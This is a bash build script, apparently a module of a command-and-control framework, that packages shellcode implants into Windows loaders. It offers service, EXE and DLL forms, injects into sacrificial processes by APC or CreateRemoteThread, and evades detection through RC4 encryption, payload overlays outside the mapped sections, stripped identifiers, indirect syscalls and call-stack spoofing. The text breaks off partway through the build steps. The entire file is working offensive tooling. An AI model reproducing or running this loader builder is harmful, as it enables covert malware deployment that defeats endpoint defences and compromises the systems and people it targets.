#!/usr/bin/env bash
# Build a self-unpacking Windows loader from a Donut sRDI shellcode blob or
# Crystal Palace PICO container.
#
# Runs on the C2 as a local module ("loader_windows"). Requires:
#   * a MinGW-w64 cross compiler matching --arch
#     (Linux: apt install gcc-mingw-w64-x86-64 / gcc-mingw-w64-i686,
#      Windows/msys2: mingw-w64-x86_64-gcc / mingw-w64-i686-gcc)
#   * a native C compiler (cc/gcc/clang) for the small RC4 pack helper
#   * nasm when --smw on (the default) on x64
#
# --inject apc/ct produces two layers: a real loader DLL that is RC4-encrypted
# and embedded in the host, and the host itself. --inject self produces one
# plain executable that decrypts the blob and calls it in-process, with no
# stage DLL, injection, child process, or syscall spoofing. --format picks the
# host container:
#
#   service  one-shot Windows service executable (default)
#   exe      plain console executable (no service code)
#   dll      DLL exporting Run() for in-memory or normal loading
#
# In every on-disk container the RC4-encrypted shellcode is appended past
# SizeOfImage as wrapped base64 with an OVL2 trailer (see overlay.c), so the
# mapped section table carries no high-entropy payload blob; the container
# reads its own file at run time (overlay_read.c). A DLL that may be mapped
# from memory cannot read its own file, so --format dll keeps the ciphertext in
# a data section instead.
#
# The packed artifacts are embedded with .incbin (stage_data.S), not RCDATA,
# so the DLL form works when mapped in memory. Shared payload sources are
# mirrored into the operator workspace next to this module: rc4 comes from
# ../../c_agent/, ntsys and smw from ../common/.
set -euo pipefail

SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
C2_SRC="$SCRIPT_DIR/../../c_agent"
C2_WIN="$C2_SRC/src/platform/windows"
C2_INCLUDE="$C2_SRC/include"
ZIG_BIN="$(command -v zig)"

# Release image policy mirrors the C agent: size-first code, no compiler
# ident, no unwind tables or stack protector, one section per function/data so
# the linker can drop unreachable code, stripped symbols, and no PE build-id.
# The scrub step removes the .buildid section the optimized driver link leaves.
RELEASE_CFLAGS="-Os -DNDEBUG -fno-builtin -fno-ident -ffunction-sections -fdata-sections -fno-asynchronous-unwind-tables -fno-unwind-tables -fno-stack-protector -Wno-macro-redefined -Wno-#warnings"
RELEASE_LDFLAGS="-Wl,--gc-sections -Wl,-s"

# zig's driver adds /Brepro for optimized PE links, which leaves a .buildid
# section even with -Wl,-s. Clear its name/data and the debug directory after
# linking, then write the real build epoch, VERSIONINFO/asInvoker-manifest
# resource tree, and final checksum the module preflight requires. objcopy is
# deliberately not used: its PE section removal produces images Windows rejects
# as invalid.
strip_image() {
	local file="$1"
	if [[ -n "${PACK_OUT:-}" && -x "./$PACK_OUT" ]]; then
		"./$PACK_OUT" scrub "$file"
	fi
}

# overlay_image appends the RC4 ciphertext to the final image as 76-column
# base64 text plus a blob index and OVL2 trailer, past SizeOfImage, and re-stamps the
# PE checksum. The running container reads its own file and decodes it, so the
# mapped section table carries no high-entropy payload blob. It runs after
# scrub/identity; a container that may be mapped from memory keeps its payload
# in a data section instead and skips this step.
overlay_image() {
	local file="$1"
	shift
	if [[ -n "${OVERLAY_OUT:-}" && -x "./$OVERLAY_OUT" && -f payload.bin ]]; then
		"./$OVERLAY_OUT" "$file" "$@" payload.bin
	fi
}

# ---- parameters (defaults mirror config.json) ----
SHELLCODE=""
OUTPUT=""
PROCESS="dllhost.exe"
PROCESS_ARGS=""
ARCH="x64"
KEY=""
INJECT="self"
INJECT_EXPLICIT=0
FORMAT="exe"
SMW="on"
VERIFY_MS="5000"
DEBUG_FLAG=""
DEBUG_CHILD="0"
CC_OVERRIDE=""

print_usage() {
	cat <<'EOF'
usage: build.sh --shellcode <agent.bin> [options]

options:
  --shellcode <path>   Donut sRDI shellcode or Crystal Palace PICO .bin to embed (PICO requires x64)
  --output <path>      output file (default: <shellcode dir>/<name>_svc.exe
                       for service, <name>_loader.exe for exe,
                       <name>_loader.dll for dll)
  --format <exe|dll|service>
                       host container to build (default: exe)
                         service = resident Windows service (injects once,
                                   reports RUNNING and stays up until stopped)
                         exe     = plain console executable
                         dll     = DLL exporting Run()
  --process <name>     sacrificial process: bare name (System32) or full path
                       (default: dllhost.exe, e.g. svchost.exe)
  --process-args <s>   optional args for the sacrificial process
  --arch <x64|x86>     architecture of blob and loader (default: x64)
  --cc <cmd>           cross compiler command, optionally with arguments
                       (default: zig cc -target x86_64-windows-gnu, or
                       zig cc -target x86-windows-gnu for --arch x86;
                       install zig from https://ziglang.org/download)
  --key <hex>          RC4 key for the shellcode blob as hex; random 16-byte
                       key when omitted
  --inject <self|apc|ct>
                       load method: self = run in the loader's own process
                       (default; requires --format exe or dll; no stage DLL,
                       no child process, no injection), apc = early-bird
                       QueueUserAPC into a sacrificial process, ct = classic
                       CreateRemoteThread (needs a sacrificial that stays
                       alive). --inject selects where the payload runs, not
                       whether the loader is hardened: --smw applies to every
                       path.
  --smw <on|off>       SilentMoonwalk call-stack spoofing for the loader's
                       indirect syscalls (x64 only; default: on)
  --verify-ms <n>      milliseconds to watch the spawned process after
                       injection before declaring success (default: 5000)
  --debug              keep verbose diagnostics in the binaries (default: no;
                       production builds compile all logging out)
  --debug-child        run the sacrificial process as a debuggee so the loader
                       reports its first exception and exit code (implies
                       --debug; lab builds only)
EOF
}

# resolve to an absolute path without requiring the target to exist
abspath() {
	local p="$1"
	case "$p" in
	/* | [A-Za-z]:* | //*)
		printf '%s' "$p"
		;;
	*)
		local d b resolved
		d="$(dirname "$p")"
		b="$(basename "$p")"
		if resolved="$(cd "$d" 2>/dev/null && pwd)"; then
			printf '%s/%s' "$resolved" "$b"
		else
			printf '%s/%s' "$(pwd)" "$p"
		fi
		;;
	esac
}

needs_value() {
	case "$1" in
	--shellcode | --output | --process | --process-args | --process_args | --arch | --cc | --key | --inject | --format | --smw | --verify-ms | --verify_ms)
		return 0
		;;
	esac
	return 1
}

set_opt() {
	local key="$1" val="$2"
	case "$key" in
	--shellcode) SHELLCODE="$val" ;;
	--output) OUTPUT="$val" ;;
	--process) PROCESS="$val" ;;
	--process-args | --process_args) PROCESS_ARGS="$val" ;;
	--arch) ARCH="$val" ;;
	--cc) CC_OVERRIDE="$val" ;;
	--key) KEY="$val" ;;
	--inject)
		INJECT="$val"
		INJECT_EXPLICIT=1
		;;
	--format) FORMAT="$val" ;;
	--smw)
		case "$val" in
		on | true | 1 | yes | "") SMW="on" ;;
		off | false | 0 | no) SMW="off" ;;
		*) SMW="$val" ;;
		esac
		;;
	--verify-ms | --verify_ms) VERIFY_MS="$val" ;;
	--debug-child | --debug_child)
		case "$val" in
		false | 0 | no | "") DEBUG_CHILD="0" ;;
		*) DEBUG_CHILD="1" ;;
		esac
		# the debugger path logs via the DEBUG-gated helpers
		[[ "$DEBUG_CHILD" == "1" ]] && DEBUG_FLAG="1"
		;;
	--debug)
		case "$val" in
		true | 1 | yes) DEBUG_FLAG="1" ;;
		false | 0 | no | "") DEBUG_FLAG="" ;;
		*) DEBUG_FLAG="1" ;;
		esac
		;;
	esac
}

# ---- parse args (order independent, tolerant of unknown flags such as the
# ---- universal --token/--user/--ticket injected by the C2 console)
while [[ $# -gt 0 ]]; do
	case "$1" in
	--help | -h)
		print_usage
		exit 0
		;;
	--debug-child | --debug_child)
		if [[ $# -ge 2 ]] && [[ "$2" != --* ]]; then
			case "$2" in
			false | 0 | no | "") DEBUG_CHILD="0" ;;
			*) DEBUG_CHILD="1" ;;
			esac
			shift 1
		else
			DEBUG_CHILD="1"
		fi
		# the debugger path logs via the DEBUG-gated helpers
		[[ "$DEBUG_CHILD" == "1" ]] && DEBUG_FLAG="1"
		shift 1
		;;
	--debug)
		# boolean-ish flag; may be followed by an explicit value from the C2
		# console (--debug false/true) or appear bare
		if [[ $# -ge 2 ]] && [[ "$2" != --* ]]; then
			case "$2" in
			true | 1 | yes) DEBUG_FLAG="1" ;;
			false | 0 | no | "") DEBUG_FLAG="" ;;
			*) DEBUG_FLAG="1" ;;
			esac
			shift 1
		else
			DEBUG_FLAG="1"
		fi
		shift 1
		;;
	--*=*)
		set_opt "${1%%=*}" "${1#*=}"
		shift 1
		;;
	--*)
		if needs_value "$1" && [[ $# -ge 2 ]] && [[ "$2" != --* ]]; then
			set_opt "$1" "$2"
			shift 2
		else
			set_opt "$1" ""
			shift 1
		fi
		;;
	*)
		shift 1
		;;
	esac
done

# zig is the explicit cross compiler: one pinned toolchain across hosts keeps
# the generated loader byte-for-byte consistent (the reflective stage is very
# sensitive to compiler/linker differences, e.g. TLS layout). --cc still
# overrides it, e.g. to use a mingw-w64 gcc.
case "$ARCH" in
x64 | amd64)
	DEFAULT_CC="zig cc -target x86_64-windows-gnu"
	ARCH_SMW_OK=1
	NASM_FORMAT="win64"
	;;
x86 | 386)
	DEFAULT_CC="zig cc -target x86-windows-gnu"
	ARCH_SMW_OK=0
	NASM_FORMAT=""
	;;
*)
	echo "[-] unsupported arch: $ARCH (use x64 or x86)" >&2
	exit 1
	;;
esac

# --cc overrides the default cross compiler. The value may carry arguments
# (e.g. "zig cc -target x86_64-windows-gnu"), so keep it as an array.
if [[ -n "$CC_OVERRIDE" ]]; then
	read -r -a CC_CMD <<<"$CC_OVERRIDE"
else
	read -r -a CC_CMD <<<"$DEFAULT_CC"
fi
CC="${CC_CMD[0]}"

# A service container runs the payload from the service process, so it needs a
# remote-injection path. Only an explicit --inject overrides that; otherwise
# format=service selects apc instead of failing on the self default.
if [[ "$FORMAT" == service && "$INJECT_EXPLICIT" == 0 ]]; then
	INJECT="apc"
fi

# In-process self-load. It omits the stage DLL, the reflective mapping, the
# sacrificial process, and verification, but it is a first-class loading path,
# so every hardening option still applies: silent moonwalk spoofs the
# syscalls this container issues exactly as it does for remote injection.
SELF_CONTAINER=0
if [[ "$INJECT" == self ]]; then
	case "$FORMAT" in
	exe | dll) ;;
	*)
		echo "[-] --inject self runs the loader's own process; use --format exe or dll, or --inject apc/ct for a service container" >&2
		exit 1
		;;
	esac
	SELF_CONTAINER=1
fi

SMW_FLAG=""
[[ "$SMW" == on && "$ARCH_SMW_OK" == 1 ]] && SMW_FLAG="-DNTSYS_SMW"

# A DLL may be mapped from memory instead of loaded from disk, so it cannot
# read its own file and keeps the ciphertext in a data section. Every on-disk
# container (exe, service) carries the payload in an appended overlay, outside
# the mapped sections.
EMBED_PAYLOAD=0
[[ "$FORMAT" == dll ]] && EMBED_PAYLOAD=1

HOSTCC=""
for c in cc gcc clang; do
	if command -v "$c" >/dev/null 2>&1; then
		HOSTCC="$c"
		break
	fi
done

# ---- validate ----
if [[ -z "$SHELLCODE" ]]; then
	echo "[-] --shellcode is required" >&2
	print_usage
	exit 1
fi
if [[ ! -f "$SHELLCODE" ]]; then
	echo "[-] shellcode file not found: $SHELLCODE" >&2
	exit 1
fi
if [[ -z "$HOSTCC" ]]; then
	echo "[-] no host C compiler found (need cc/gcc/clang for the RC4 pack helper)" >&2
	exit 1
fi
if ! command -v "$CC" >/dev/null 2>&1; then
	echo "[-] missing cross compiler: $CC" >&2
	echo "    install zig and put it on PATH (https://ziglang.org/download), or" >&2
	echo "    pass --cc to use a mingw-w64 gcc instead" >&2
	exit 1
fi
if [[ -n "$SMW_FLAG" ]] && ! command -v nasm >/dev/null 2>&1; then
	echo "[-] missing nasm (required when --smw on for any inject path; use --smw off to disable)" >&2
	exit 1
fi
case "$FORMAT" in
service | exe | dll) ;;
*)
	echo "[-] unsupported --format: $FORMAT (use service, exe or dll)" >&2
	exit 1
	;;
esac
if [[ "$SMW" != on && "$SMW" != off ]]; then
	echo "[-] unsupported --smw: $SMW (use on or off)" >&2
	exit 1
fi
case "$INJECT" in
apc | ct | self) ;;
*)
	echo "[-] unsupported --inject: $INJECT (use apc, ct or self)" >&2
	exit 1
	;;
esac
if [[ ! "$VERIFY_MS" =~ ^[0-9]+$ ]]; then
	echo "[-] --verify-ms must be a non-negative integer" >&2
	exit 1
fi

SHELLCODE_ABS="$(abspath "$SHELLCODE")"

# ---- default output name reflects the format ----
if [[ -z "$OUTPUT" ]]; then
	base="$(basename "$SHELLCODE_ABS")"
	case "$base" in
	*.bin) base="${base%.bin}" ;;
	*.*) base="${base%.*}" ;;
	esac
	case "$base" in
	*.exe) base="${base%.exe}" ;;
	esac
	case "$FORMAT" in
	service) OUTPUT="$(dirname "$SHELLCODE_ABS")/${base}_svc.exe" ;;
	exe) OUTPUT="$(dirname "$SHELLCODE_ABS")/${base}_loader.exe" ;;
	dll) OUTPUT="$(dirname "$SHELLCODE_ABS")/${base}_loader.dll" ;;
	esac
fi
OUTPUT_ABS="$(abspath "$OUTPUT")"
mkdir -p "$(dirname "$OUTPUT_ABS")"

if [[ "$FORMAT" == service ]]; then
	STAGE_SERVICE_FLAG=""
else
	STAGE_SERVICE_FLAG="-DSTAGED_LOADER_NO_SERVICE"
fi

echo "[+] staged_loader build:"
if [[ -n "$SMW_FLAG" ]]; then
	SMW_DESC="enabled (x64)"
elif [[ "$ARCH_SMW_OK" == 1 ]]; then
	SMW_DESC="disabled"
else
	SMW_DESC="n/a (x86)"
fi
echo "    shellcode: $SHELLCODE_ABS ($(wc -c <"$SHELLCODE_ABS" | tr -d '[:space:]') bytes)"
echo "    arch:      $ARCH"
echo "    format:    $FORMAT"
echo "    process:   $PROCESS${PROCESS_ARGS:+ args: $PROCESS_ARGS}"
echo "    inject:    $INJECT"
echo "    key:       $([[ -n "$KEY" ]] && echo 'provided' || echo 'random (generated)')"
if [[ "$SELF_CONTAINER" == 1 ]]; then
	echo "    stage:     none (in-process runner)"
else
	echo "    stage:     packed (RC4 stage DLL + shellcode blob)"
fi
if [[ "$EMBED_PAYLOAD" == 1 ]]; then
	echo "    payload:   data section (a DLL may be mapped from memory)"
else
	echo "    payload:   overlay past SizeOfImage (not in the section table)"
fi
echo "    smw:       $SMW_DESC"
echo "    verify:    ${VERIFY_MS} ms"
echo "    output:    $OUTPUT_ABS"
echo "    logging:   $([[ -n "$DEBUG_FLAG" ]] && echo 'DEBUG (verbose, keep in binary)' || echo 'none (compiled out)')"
[[ "$DEBUG_CHILD" == "1" ]] && echo "    child:     debuggee (report first exception + exit code)"

# ---- build in a scratch dir so no artifacts pollute the module tree ----
BUILDDIR="$(mktemp -d "${TMPDIR:-/tmp}/staged_loader.XXXXXX")"
trap 'rm -rf "$BUILDDIR"' EXIT

cp "$SCRIPT_DIR"/loader.c "$SCRIPT_DIR"/loader_inject.c "$SCRIPT_DIR"/loader_service.c \
	"$SCRIPT_DIR"/loader_internal.h "$SCRIPT_DIR"/selfload.c "$SCRIPT_DIR"/stager.c "$SCRIPT_DIR"/dllhost.c \
	"$SCRIPT_DIR"/bootstrap.c "$SCRIPT_DIR"/bootstrap.h \
	"$SCRIPT_DIR"/reflect.c "$SCRIPT_DIR"/reflect.h \
	"$SCRIPT_DIR"/stage_abi.h "$SCRIPT_DIR"/stage_data.h \
	"$SCRIPT_DIR"/pack.c "$SCRIPT_DIR"/overlay.c "$SCRIPT_DIR"/overlay_read.c \
	"$SCRIPT_DIR"/overlay_read.h "$SCRIPT_DIR"/config.h \
	"$SCRIPT_DIR"/winapi.c "$SCRIPT_DIR"/winapi.h \
	"$SCRIPT_DIR"/winapi_types.h "$SCRIPT_DIR"/wl_hashes.h \
	"$SCRIPT_DIR"/wide.h \
	"$SCRIPT_DIR"/../../c_agent/src/freestanding/rc4.c \
	"$SCRIPT_DIR"/../common/ntsys.c "$SCRIPT_DIR"/../common/ntsys.h \
	"$SCRIPT_DIR"/../../c_agent/src/pe_identity/pe_identity.c \
	"$SCRIPT_DIR"/../../c_agent/src/pe_identity/pe_identity.h \
	"$SCRIPT_DIR"/../Crystal-Kit/wrapper/pico_container.c \
	"$SCRIPT_DIR"/../Crystal-Kit/wrapper/pico_container.h \
	"$BUILDDIR"/
cp "$C2_WIN"/api.c "$C2_WIN"/api.h "$C2_WIN"/api_hash.h \
	"$C2_WIN"/api_registry.h "$C2_WIN"/ndll.c "$C2_WIN"/ndll.h \
	"$C2_WIN"/pe_export.c "$C2_WIN"/pe_export.h "$C2_WIN"/crt.c \
	"$C2_WIN"/heap.h "$C2_WIN"/crt_format.c "$C2_WIN"/crt_format.h \
	"$C2_WIN"/syscall.c "$C2_WIN"/syscall_amd64.S "$BUILDDIR"/
# rc4.c includes its header as "util/rc4.h" (the c_agent util/ layout), so
# keep that path here too.
mkdir -p "$BUILDDIR/util"
cp "$SCRIPT_DIR"/../../c_agent/include/util/rc4.h "$BUILDDIR/util/"
if [[ -n "$SMW_FLAG" ]]; then
	mkdir -p "$BUILDDIR/smw"
	cp "$SCRIPT_DIR"/../common/smw/* "$BUILDDIR/smw/"
fi

# ---- bake build config into config.h (escape C wide strings) ----
esc_c() {
	printf '%s' "$1" | sed 's/\\/\\\\/g; s/"/\\"/g; s/\r/\\r/g; s/\t/\\t/g'
}

if [[ "$PROCESS" == *$'\n'* || "$PROCESS" == *$'\r'* || "$PROCESS_ARGS" == *$'\n'* || "$PROCESS_ARGS" == *$'\r'* ]]; then
	echo "[-] process and process-args must not contain newlines" >&2
	exit 1
fi
{
	printf '/* generated by build.sh */\n'
	printf '#ifndef STAGED_LOADER_CONFIG_H\n'
	printf '#define STAGED_LOADER_CONFIG_H\n'
	if [[ "$SELF_CONTAINER" == 1 ]]; then
		printf '#define SELF_LOAD 1\n'
		printf '#define STAGED_LOADER_SELF 1\n'
		printf '#define STAGED_LOADER_NO_SERVICE 1\n'
	else
		printf '#define SACRIFICIAL_PROCESS L"%s"\n' "$(esc_c "$PROCESS")"
		printf '#define SACRIFICIAL_ARGS L"%s"\n' "$(esc_c "$PROCESS_ARGS")"
		printf '#define INJECT_VERIFY_MS %s\n' "$VERIFY_MS"
		printf '#define INJECT_DEBUG_CHILD %s\n' "$DEBUG_CHILD"
	fi
	printf '#endif /* STAGED_LOADER_CONFIG_H */\n'
} >"$BUILDDIR/config.h"

# Native MinGW gcc needs a Windows temp path when invoked from MSYS/Cygwin;
# otherwise it falls back to C:\Windows and fails to create temporary files.
# TMPDIR stays a POSIX path for mktemp; TMP/TEMP are what gcc reads.
if command -v cygpath >/dev/null 2>&1; then
	TMP_WIN="$(cygpath -w "${TMPDIR:-${TMP:-/tmp}}")"
	export TMP="$TMP_WIN" TEMP="$TMP_WIN"
fi

cd "$BUILDDIR"

# ---- shared freestanding C runtime and indirect-syscall layer ----
# Loader sources use the c_agent CRT/API/syscall objects, so no import
# library is linked and no kernel32/ntdll import descriptor is emitted.
C2_CFLAGS="$RELEASE_CFLAGS -D_errno=crt_errno -fno-builtin -Wno-inconsistent-dllimport -I. -I$C2_INCLUDE"
C2_OBJS=""
for c2_src in api.c ndll.c pe_export.c crt.c crt_format.c syscall.c; do
	c2_obj="${c2_src%.c}.o"
	"${CC_CMD[@]}" $C2_CFLAGS -c "$c2_src" -o "$c2_obj"
	C2_OBJS="$C2_OBJS $c2_obj"
done
if [[ "$ARCH" == x64 || "$ARCH" == amd64 ]]; then
	"${CC_CMD[@]}" -c syscall_amd64.S -o syscall_amd64.o
	C2_OBJS="$C2_OBJS syscall_amd64.o"
fi
"${CC_CMD[@]}" $C2_CFLAGS -c winapi.c -o winapi.o
C2_OBJS="$C2_OBJS winapi.o"

link_pe() {
	local out="$1" subsystem="$2" entry="$3" dll="$4"
	shift 4
	local machine="AMD64"
	[[ "$ARCH" == x86 || "$ARCH" == 386 ]] && machine="X86"
	local dll_flag=()
	[[ "$dll" == 1 ]] && dll_flag=(-DLL -EXPORT:Run)
	"$ZIG_BIN" lld-link -lldmingw -NOLOGO -NODEFAULTLIB -MACHINE:"$machine" \
		-STACK:1048576 -TIMESTAMP:0 -NOIMPLIB -SUBSYSTEM:"$subsystem" \
		-ENTRY:"$entry" ${dll_flag[@]+"${dll_flag[@]}"} -OUT:"$out" "$@" $C2_OBJS
}

# ---- RC4-encrypt the blob + write key.bin (host-native helper) ----
# MinGW's gcc driver appends .exe to extension-less -o names, so pick the
# actual binary name instead of assuming ./pack.
PACK_OUT="pack"
"$HOSTCC" -O2 -Wall -o "$PACK_OUT" pack.c pe_identity.c rc4.c
if [[ ! -x "$PACK_OUT" && -x "pack.exe" ]]; then
	PACK_OUT="pack.exe"
fi
if [[ -n "$KEY" ]]; then
	./"$PACK_OUT" "$SHELLCODE_ABS" payload.bin key.bin "$KEY"
else
	./"$PACK_OUT" "$SHELLCODE_ABS" payload.bin key.bin
fi

# Host-native overlay packer. Every on-disk container appends its ciphertext
# past SizeOfImage and reads it back at run time, so a build that cannot
# produce the helper must fail instead of emitting an image without a payload.
OVERLAY_OUT=""
if [[ "$EMBED_PAYLOAD" == 0 ]]; then
	"$HOSTCC" -O2 -Wall -o overlay overlay.c
	if [[ -x "overlay" ]]; then
		OVERLAY_OUT="overlay"
	elif [[ -x "overlay.exe" ]]; then
		OVERLAY_OUT="overlay.exe"
	else
		echo "[-] overlay helper failed to build" >&2
		exit 1
	fi
fi

# ---- PICO container support (shared with Crystal-Kit's loader; x64 only) ----
PICO_OBJ=""
if [[ "$ARCH" == x64 || "$ARCH" == amd64 ]]; then
	"${CC_CMD[@]}" $RELEASE_CFLAGS -Wall -Wextra -I. -c pico_container.c -o pico_container.o
	PICO_OBJ="pico_container.o"
fi

# ---- in-process loader: one PE, one encrypted blob, no stage ----
# Selected with --inject self --format exe (console main) or dll (exported
# Run). It omits the stage DLL, reflective mapping, injection of another
# process, and the child-process verification loop. It keeps the hardening
# that belongs to the loader rather than to injection: the indirect-syscall
# layer and, with --smw on, SilentMoonwalk call-stack spoofing.
if [[ "$SELF_CONTAINER" == 1 ]]; then
	{
		printf '/* build %s */\n' "$BUILDDIR"
		cat <<'EOF'
#if defined(__i386__)
#define SYM(x) _##x
#else
#define SYM(x) x
#endif
.section .rdata,"dr"
.global SYM(staged_loader_key_start)
SYM(staged_loader_key_start):
.incbin "key.bin"
.global SYM(staged_loader_key_end)
SYM(staged_loader_key_end):
EOF
		if [[ "$EMBED_PAYLOAD" == 1 ]]; then
			cat <<'EOF'
.global SYM(staged_loader_payload_start)
SYM(staged_loader_payload_start):
.incbin "payload.bin"
.global SYM(staged_loader_payload_end)
SYM(staged_loader_payload_end):
EOF
		fi
	} >stage_data.S

	"${CC_CMD[@]}" -c stage_data.S -o stage_data.o
	SELF_DLL_FLAG=""
	SELF_BUILT=loader_out.exe
	SELF_SUBSYSTEM=CONSOLE
	SELF_ENTRY=main
	SELF_IS_DLL=0
	if [[ "$FORMAT" == dll ]]; then
		SELF_DLL_FLAG="-DSELF_DLL=1 -DSTAGED_PAYLOAD_EMBEDDED=1"
		SELF_BUILT=loader_out.dll
		SELF_SUBSYSTEM=WINDOWS
		SELF_ENTRY=DllMainCRTStartup
		SELF_IS_DLL=1
	fi
	"${CC_CMD[@]}" $RELEASE_CFLAGS -Wall -Wextra -DUNICODE -D_UNICODE \
		-DWINVER=0x0601 -D_WIN32_WINNT=0x0601 $SELF_DLL_FLAG $SMW_FLAG \
		-I. -c selfload.c -o selfload.o
	"${CC_CMD[@]}" $RELEASE_CFLAGS -Wall -Wextra -c rc4.c -o rc4.o
	"${CC_CMD[@]}" $RELEASE_CFLAGS $C2_CFLAGS -c overlay_read.c -o overlay_read.o
	SELF_OBJS="selfload.o rc4.o stage_data.o overlay_read.o $PICO_OBJ"
	if [[ "$ARCH" == x64 || "$ARCH" == amd64 ]]; then
		# The in-process container issues the same indirect syscalls as the
		# injected one, so it carries the same ntsys layer and, when smw is
		# on, the same desync spoofer.
		"${CC_CMD[@]}" $RELEASE_CFLAGS -Wall -Wextra $SMW_FLAG -I. -c ntsys.c -o ntsys.o
		SELF_OBJS="$SELF_OBJS ntsys.o"
		if [[ -n "$SMW_FLAG" ]]; then
			mkdir -p smw
			"${CC_CMD[@]}" $RELEASE_CFLAGS -Wall -Wextra -DSMW_USE_NDLL -I. \
				-c smw/SilentMoonwalk.c -o smw/SilentMoonwalk.o
			nasm -f "$NASM_FORMAT" smw/DesyncSpoofer.asm -o smw/DesyncSpoofer.o
			SELF_OBJS="$SELF_OBJS smw/SilentMoonwalk.o smw/DesyncSpoofer.o"
		fi
	fi
	link_pe "$SELF_BUILT" "$SELF_SUBSYSTEM" "$SELF_ENTRY" "$SELF_IS_DLL" $SELF_OBJS

	if [[ ! -s "$SELF_BUILT" ]]; then
		echo "[-] link produced an empty output" >&2
		exit 1
	fi
	strip_image "$SELF_BUILT"
	if [[ "$EMBED_PAYLOAD" == 0 ]]; then
		overlay_image "$SELF_BUILT"
	fi
	magic="$(head -c 2 "$SELF_BUILT" | od -An -tx1 | tr -d ' \n')"
	if [[ "$magic" != "4d5a" ]]; then
		echo "[-] output is not a PE ($magic)" >&2
		exit 1
	fi

	cp "$SELF_BUILT" "$OUTPUT_ABS"
	SIZE="$(wc -c <"$OUTPUT_ABS" | tr -d '[:space:]')"
	echo "[+] generated payload: $OUTPUT_ABS ($SIZE bytes)"
	if command -v sha256sum >/dev/null 2>&1; then
		echo "    sha256: $(sha256sum "$OUTPUT_ABS" | awk '{print $1}')"
	elif command -v shasum >/dev/null 2>&1; then
		echo "    sha256: $(shasum -a 256 "$OUTPUT_ABS" | awk '{print $1}')"
	fi
	exit 0
fi

INJECT_FLAG=""
[[ "$INJECT" == ct ]] && INJECT_FLAG="-DCLASSIC_INJECT"

# ---- build the stage DLL (the real loader, mapped only in memory) ----
STAGE_CFLAGS="$RELEASE_CFLAGS -Wall -Wextra ${DEBUG_FLAG:+-DDEBUG} $INJECT_FLAG $STAGE_SERVICE_FLAG -DUNICODE -D_UNICODE -DWINVER=0x0601 -D_WIN32_WINNT=0x0601 $SMW_FLAG"
"${CC_CMD[@]}" $STAGE_CFLAGS -I. -c loader.c -o loader_stage.o
"${CC_CMD[@]}" $STAGE_CFLAGS -I. -c loader_inject.c -o loader_inject.o
"${CC_CMD[@]}" $STAGE_CFLAGS -I. -c loader_service.c -o loader_service.o
"${CC_CMD[@]}" $RELEASE_CFLAGS -Wall -Wextra $SMW_FLAG -I. -c ntsys.c -o ntsys.o
"${CC_CMD[@]}" $RELEASE_CFLAGS -Wall -Wextra -c rc4.c -o rc4.o
STAGE_OBJS="loader_stage.o loader_inject.o loader_service.o rc4.o ntsys.o $PICO_OBJ"
if [[ -n "$SMW_FLAG" ]]; then
	"${CC_CMD[@]}" $RELEASE_CFLAGS -Wall -Wextra -DSMW_USE_NDLL -I. -c smw/SilentMoonwalk.c -o smw/SilentMoonwalk.o
	nasm -f "$NASM_FORMAT" smw/DesyncSpoofer.asm -o smw/DesyncSpoofer.o
	STAGE_OBJS="$STAGE_OBJS smw/SilentMoonwalk.o smw/DesyncSpoofer.o"
fi
# -DLL keeps the base relocation table; the reflective loader needs it to
# map the stage away from its preferred base.
link_pe stage.dll WINDOWS DllMainCRTStartup 1 $STAGE_OBJS

if [[ ! -s stage.dll ]]; then
	echo "[-] stage DLL link produced an empty output" >&2
	exit 1
fi
if [[ "$(head -c 2 stage.dll | od -An -tx1 | tr -d ' \n')" != "4d5a" ]]; then
	echo "[-] stage DLL is not a PE" >&2
	exit 1
fi
strip_image stage.dll

# ---- RC4-encrypt the stage DLL (fresh random key per build) ----
./"$PACK_OUT" stage.dll stage.bin stage_key.bin

# ---- embed the packed artifacts as a data section (.incbin) ----
# The C side refers to the plain C names, but 32-bit PE/COFF decorates C
# symbols with a leading underscore. GCC preprocesses this .S, so pick the
# right spelling per target; otherwise the i686 host link fails with
# "undefined reference to staged_loader_stage_start".
# Zig's global cache is keyed on the source text, not on the .incbin inputs,
# so a byte-identical stage_data.S would make it silently reuse a previous
# build's stage_data.o (old stage/payload/key). Emit a per-build unique
# comment to force a cache miss while everything else still hits the cache.
{
	printf '/* build %s */\n' "$BUILDDIR"
	cat <<'EOF'
#if defined(__i386__)
#define SYM(x) _##x
#else
#define SYM(x) x
#endif
.section .rdata,"dr"
EOF
	if [[ "$EMBED_PAYLOAD" == 1 ]]; then
		cat <<'EOF'
.global SYM(staged_loader_stage_start)
SYM(staged_loader_stage_start):
.incbin "stage.bin"
.global SYM(staged_loader_stage_end)
SYM(staged_loader_stage_end):
EOF
	fi
	cat <<'EOF'
.global SYM(staged_loader_stage_key_start)
SYM(staged_loader_stage_key_start):
.incbin "stage_key.bin"
.global SYM(staged_loader_stage_key_end)
SYM(staged_loader_stage_key_end):
EOF
	if [[ "$EMBED_PAYLOAD" == 1 ]]; then
		cat <<'EOF'
.global SYM(staged_loader_payload_start)
SYM(staged_loader_payload_start):
.incbin "payload.bin"
.global SYM(staged_loader_payload_end)
SYM(staged_loader_payload_end):
EOF
	fi
	cat <<'EOF'
.global SYM(staged_loader_key_start)
SYM(staged_loader_key_start):
.incbin "key.bin"
.global SYM(staged_loader_key_end)
SYM(staged_loader_key_end):
EOF
} >stage_data.S
"${CC_CMD[@]}" -c stage_data.S -o stage_data.o

# ---- build the host container ----
"${CC_CMD[@]}" $RELEASE_CFLAGS -Wall -Wextra ${DEBUG_FLAG:+-DDEBUG} -c bootstrap.c -o bootstrap.o
"${CC_CMD[@]}" $RELEASE_CFLAGS -Wall -Wextra ${DEBUG_FLAG:+-DDEBUG} -c reflect.c -o reflect.o
"${CC_CMD[@]}" $RELEASE_CFLAGS -Wall -Wextra -c rc4.c -o rc4_host.o
"${CC_CMD[@]}" $RELEASE_CFLAGS $C2_CFLAGS -c overlay_read.c -o overlay_read.o

EMBED_FLAG=""
[[ "$EMBED_PAYLOAD" == 1 ]] && EMBED_FLAG="-DSTAGED_PAYLOAD_EMBEDDED=1"
HOST_OBJS="bootstrap.o reflect.o rc4_host.o stage_data.o overlay_read.o"
if [[ "$FORMAT" == dll ]]; then
	"${CC_CMD[@]}" $RELEASE_CFLAGS -Wall -Wextra ${DEBUG_FLAG:+-DDEBUG} $EMBED_FLAG -c dllhost.c -o host.o
	# --dynamicbase lets the DLL relocate when mapped in memory.
	link_pe loader_out.dll WINDOWS DllMainCRTStartup 1 host.o $HOST_OBJS
